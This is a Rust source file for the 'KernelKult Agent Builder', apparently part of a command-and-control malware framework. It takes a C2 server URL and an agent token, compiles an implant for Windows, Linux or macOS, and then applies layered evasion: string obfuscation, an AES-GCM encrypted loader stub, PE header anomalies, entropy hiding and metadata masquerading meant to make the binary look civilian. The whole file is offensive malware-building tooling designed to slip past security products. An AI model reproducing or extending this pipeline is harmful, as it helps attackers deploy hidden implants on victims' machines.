mod config;
mod compiler;
mod obfuscator;
mod encryptor;
mod packer;
use clap::Parser;
use std::path::Path;
use std::process;

/// KernelKult Agent Builder - Cross-compilation and configuration tool.
#[derive(Parser, Debug)]
#[command(name = "kernelkult-builder", version, about)]
struct Args {
    /// C2 Server URL (required)
    #[arg(long)]
    c2_url: String,

    /// Target platform: windows, linux, macos
    #[arg(long)]
    target: String,

    /// Agent authentication token (must match KK_AGENT_TOKEN on C2 server)
    /// Fix #1: Compiled into agent binary to authenticate with C2.
    #[arg(long)]
    agent_token: String,

    /// Encryption mode: aes or xor
    #[arg(long, default_value = "aes")]
    encryption: String,

    /// Encryption key (hex-encoded, 64 chars for AES-256)
    #[arg(long, default_value = "")]
    key: String,

    /// Output binary name (without extension)
    #[arg(long, default_value = "agent")]
    output: String,

    /// Stealth Level (0=none, 1=strings, 2=encrypt, 3=pe, 4=behavior)
    #[arg(long, default_value = "0")]
    stealth_level: u8,

    /// Enable lab mode: disables SSL cert validation in agent (use with self-signed certs/ngrok)
    /// Fix #5: SSL bypass is gated behind this flag.
    #[arg(long, default_value = "false")]
    lab: bool,
}

fn main() {
    let args = Args::parse();

    println!("[*] KernelKult Builder");
    println!("[*] C2 URL:     {}", args.c2_url);
    println!("[*] Target:     {}", args.target);
    println!("[*] Encryption: {}", args.encryption);
    println!("[*] Output:     {}", args.output);
    println!("[*] Lab Mode:   {}", args.lab);

    // Resolve paths
    let builder_dir = std::env::current_dir().unwrap();
    let project_root = builder_dir.parent().unwrap_or(&builder_dir);
    let agent_dir = project_root.join("agent");
    let config_path = agent_dir.join("src/config.rs");

    if !agent_dir.exists() {
        eprintln!("[!] Agent directory not found: {}", agent_dir.display());
        process::exit(1);
    }

    // Generate encryption key if not provided (CSPRNG)
    let enc_key = if args.key.is_empty() {
        use rand::RngCore;
        let mut key_bytes = [0u8; 32];
        rand::thread_rng().fill_bytes(&mut key_bytes);
        let hex_key: String = key_bytes.iter().map(|b| format!("{:02x}", b)).collect();

        // Fix #8: Save key to dist/<output>.key (chmod 0600) — never print to stdout
        let dist_dir = project_root.join("dist");
        let _ = std::fs::create_dir_all(&dist_dir);
        let key_file = dist_dir.join(format!("{}.key", args.output));
        if let Err(e) = std::fs::write(&key_file, &hex_key) {
            eprintln!("[!] Failed to write key file: {}", e);
        } else {
            // Set file permissions to 0600 (owner read/write only)
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let _ = std::fs::set_permissions(&key_file, std::fs::Permissions::from_mode(0o600));
            }
            println!("[+] Encryption key saved to: {} (chmod 600)", key_file.display());
            println!("[!] Keep this file secure. It is needed to decrypt agent files.");
        }
        hex_key
    } else {
        // Validation: Must be 64-char hex string
        let cleaned = args.key.trim().to_lowercase();
        if cleaned.len() != 64 || !cleaned.chars().all(|c| c.is_digit(16)) {
            eprintln!("[!] FATAL: Provided encryption key is invalid.");
            eprintln!("[!] It must be exactly 64 hex characters (32 bytes).");
            eprintln!("[!] Got: \"{}\" (length: {})", cleaned, cleaned.len());
            process::exit(1);
        }
        cleaned
    };

    // Step 1: Patch agent config
    println!("[*] Patching agent configuration...");
    if let Err(e) = config::patch_config(
        config_path.to_str().unwrap(),
        &args.c2_url,
        &args.encryption,
        &enc_key,
        &args.agent_token,
    ) {
        eprintln!("[!] Config patch failed: {}", e);
        process::exit(1);
    }

    // Step 2: Obfuscation
    let compile_dir = if args.stealth_level >= 1 {
        println!("[*] Applying Layer 1 Stealth (String Obfuscation)...");
        let temp_dir = builder_dir.join("temp_agent");
        let obfuscated_count = obfuscator::obfuscate_crate(&agent_dir, &temp_dir)
            .expect("Failed to obfuscate crate");
        println!("[+] Obfuscated {} string literals.", obfuscated_count);
        temp_dir
    } else {
        agent_dir.clone()
    };

    // Step 3: Compile initial agent
    println!("[*] Compiling core agent...");
    let initial_result = compiler::compile_agent(
        compile_dir.to_str().unwrap(),
        &args.target,
        "core_agent", // compile as intermediate name
        "kernelkult-agent",
        if args.lab { Some("lab-mode") } else { None },
    );

    // Step 4: Layer 2 Stealth (Encryption & Stub)
    let final_dest = if args.stealth_level >= 2 && initial_result.is_ok() {
        println!("[*] Applying Layer 2 Stealth (AES-GCM Payload Encryption)...");
        let core_path = initial_result.unwrap();
        
        match std::fs::read(&core_path) {
            Ok(payload) => {
                let encryptor = encryptor::PayloadEncryptor::new();
                let encrypted = encryptor.encrypt(&payload);
                
                // Create a temporary stub crate
                let stub_dir = builder_dir.join("temp_stub");
                let _ = std::fs::create_dir_all(stub_dir.join("src"));
                let _ = std::fs::write(
                    stub_dir.join("Cargo.toml"),
                    r#"[package]
name = "kernelkult-stub"
version = "0.1.0"
edition = "2021"

[dependencies]
aes-gcm = "0.10"
windows-sys = { version = "0.52", features = ["Win32_Foundation", "Win32_Security", "Win32_System_Threading", "Win32_System_Memory", "Win32_System_LibraryLoader", "Win32_System_Diagnostics_Debug", "Win32_System_SystemInformation"] }

[profile.release]
opt-level = "z"
lto = true
strip = true
panic = "abort"
"#
                );
                
                let stub_src = encryptor.generate_stub_source(&encrypted);
                let _ = std::fs::write(stub_dir.join("src/main.rs"), stub_src);
                
                println!("[*] Compiling stealth stub...");
                let final_res = compiler::compile_agent(
                    stub_dir.to_str().unwrap(),
                    &args.target,
                    &args.output,
                    "kernelkult-stub",
                    None, // Stub doesn't need features, it's just a loader
                );
                
                let _ = std::fs::remove_dir_all(stub_dir);
                let _ = std::fs::remove_file(core_path); // Cleanup intermediate core agent
                
                final_res
            },
            Err(e) => Err(format!("Failed to read core agent for encryption: {}", e))
        }
    } else if initial_result.is_ok() {
        // Just rename the core agent to the final output if no layer 2
        let core_path = initial_result.unwrap();
        let target_ext = if args.target == "windows" { ".exe" } else { "" };
        let final_path = format!("{}/../dist/{}{}", compile_dir.to_str().unwrap(), args.output, target_ext);
        let _ = std::fs::rename(&core_path, &final_path);
        Ok(final_path)
    } else {
        initial_result
    };
    
    // Step 5: Layer 3 Stealth (PE Anomalies)
    let packed_dest = if args.stealth_level >= 3 && final_dest.is_ok() && args.target == "windows" {
        println!("[*] Applying Layer 3 Stealth (PE Anomalies)...");
        let raw_path = final_dest.unwrap();
        
        let path = match std::fs::canonicalize(Path::new(&raw_path)) {
            Ok(p) => p,
            Err(_) => {
                // If canonicalize fails, try to construct a clean absolute path from current_dir
                if raw_path.contains("temp_stub/../") {
                    let clean = raw_path.replace("temp_stub/../", "");
                    std::env::current_dir().unwrap().join(clean)
                } else if raw_path.contains("temp_agent/../") {
                    let clean = raw_path.replace("temp_agent/../", "");
                    std::env::current_dir().unwrap().join(clean)
                } else {
                    Path::new(&raw_path).to_path_buf()
                }
            }
        };

        match std::fs::read(&path) {
            Ok(mut pe_data) => {
                if let Err(e) = packer::PEAnomalyPacker::add_anomalies(&mut pe_data) {
                    eprintln!("[!] Failed to apply PE anomalies: {}", e);
                    Err(e)
                } else {
                    if let Err(e) = std::fs::write(&path, pe_data) {
                        eprintln!("[!] Failed to write packed PE: {}", e);
                        Err(e.to_string())
                    } else {
                        Ok(path.to_string_lossy().to_string())
                    }
                }
            },
            Err(e) => Err(format!("Failed to read final agent {} for packing: {}", path.display(), e))
        }
    } else {
        final_dest
    };
    
    // Step 5.5: Entropy Hiding
    if args.stealth_level >= 4 && packed_dest.is_ok() && args.target == "windows" {
        println!("[*] Applying Layer 4 Stealth (Entropy Hiding)...");
        let path = packed_dest.as_ref().unwrap();
        if let Err(e) = packer::entropy::hide_entropy(path) {
            eprintln!("[!] Warning: Failed to hide entropy: {}", e);
        }
    }

    // Step 5.7: Metadata Masquerading
    if args.stealth_level >= 4 && packed_dest.is_ok() && args.target == "windows" {
        println!("[*] Applying Layer 4.5 Stealth (Civilian Masquerading)...");
        let path = packed_dest.as_ref().unwrap();
        if let Err(e) = packer::masquerade::apply_metadata(path) {
            eprintln!("[!] Warning: Failed to apply metadata masquerading: {}", e);
        }
    }

    // Step 6: Restore config placeholders & cleanup
    println!("[*] Finalizing and cleaning up...");
    let restore_res = config::restore_config(config_path.to_str().unwrap());
    if let Err(e) = restore_res {
        eprintln!("[!] Warning: Failed to restore config placeholders: {}", e);
    }

    if args.stealth_level >= 1 && compile_dir.exists() {
        if let Err(e) = std::fs::remove_dir_all(&compile_dir) {
            eprintln!("[!] Warning: Failed to remove temp directory {}: {}", compile_dir.display(), e);
        }
    }

    match packed_dest {
        Ok(path) => {
            println!("\n[+] Build successful");
            println!("[+] Agent built: {}", path);
        }
        Err(e) => {
            eprintln!("\n[!] Build failed");
            eprintln!("[!] Error: {}", e);
            process::exit(1);
        }
    }
}
